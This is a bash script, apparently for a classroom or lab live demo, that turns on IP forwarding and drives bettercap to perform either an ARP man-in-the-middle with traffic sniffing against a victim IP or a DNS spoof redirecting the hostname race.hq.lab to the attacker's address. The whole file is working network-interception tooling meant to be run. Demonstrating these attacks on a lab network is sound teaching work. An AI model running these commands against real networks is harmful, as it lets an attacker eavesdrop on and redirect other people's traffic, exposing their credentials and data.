#!/usr/bin/env bash
# One-command attacker launcher for the live demo (run on the ATTACKER machine).
# Enables IP forwarding and starts bettercap pre-loaded for ONE attack:
#   ./start-attacker.sh arp   VICTIM_IP                 # Attack 1: ARP MITM
#   ./start-attacker.sh dns   VICTIM_IP [ATTACKER_IP]   # Attack 2: DNS spoof
#
# It only prints + runs the documented steps from mitm/attack-runbook.md and
# mitm/dns-spoof-runbook.md. Nothing hidden. Cleanup still: run ./stop-attacker.sh
# (or `arp.spoof off; dns.spoof off` in bettercap, then sysctl ip_forward=0).
# ponytail: a thin, honest wrapper over bettercap -eval; no new capability.
set -euo pipefail

IFACE="${IFACE:-enp0s8}"
HOSTNAME_SPOOF="${HOSTNAME_SPOOF:-race.hq.lab}"
MODE="${1:-}"; VICTIM="${2:-}"; ATTACKER_IP="${3:-}"

usage() { sed -n '2,8p' "$0"; exit 1; }
[ -z "$MODE" ] && usage
command -v bettercap >/dev/null || { echo "bettercap not installed: sudo apt install -y bettercap"; exit 1; }

echo "[*] Enabling IP forwarding (keeps the victim alive — interception, not DoS)"
sudo sysctl -w net.ipv4.ip_forward=1 >/dev/null

case "$MODE" in
  arp)
    [ -z "$VICTIM" ] && usage
    echo "[*] ATTACK 1 — ARP MITM against $VICTIM on $IFACE"
    echo "    Capture with Wireshark: http and ip.addr == <server>"
    exec sudo bettercap -iface "$IFACE" -eval \
      "set arp.spoof.targets $VICTIM; set arp.spoof.fullduplex true; arp.spoof on; net.sniff on"
    ;;
  dns)
    [ -z "$VICTIM" ] && usage
    if [ -z "$ATTACKER_IP" ]; then
      ATTACKER_IP="$(ip -4 -o addr show "$IFACE" | awk '{print $4}' | cut -d/ -f1 | head -1)"
    fi
    [ -z "$ATTACKER_IP" ] && { echo "could not detect ATTACKER_IP on $IFACE — pass it as arg 3"; exit 1; }
    echo "[*] ATTACK 2 — DNS spoof of '$HOSTNAME_SPOOF' -> $ATTACKER_IP, victim $VICTIM"
    echo "    Capture with Wireshark: dns and dns.qry.name == \"$HOSTNAME_SPOOF\""
    exec sudo bettercap -iface "$IFACE" -eval \
      "set arp.spoof.targets $VICTIM; set arp.spoof.fullduplex true; arp.spoof on; set dns.spoof.domains $HOSTNAME_SPOOF; set dns.spoof.address $ATTACKER_IP; set dns.spoof.all true; dns.spoof on"
    ;;
  *) usage ;;
esac
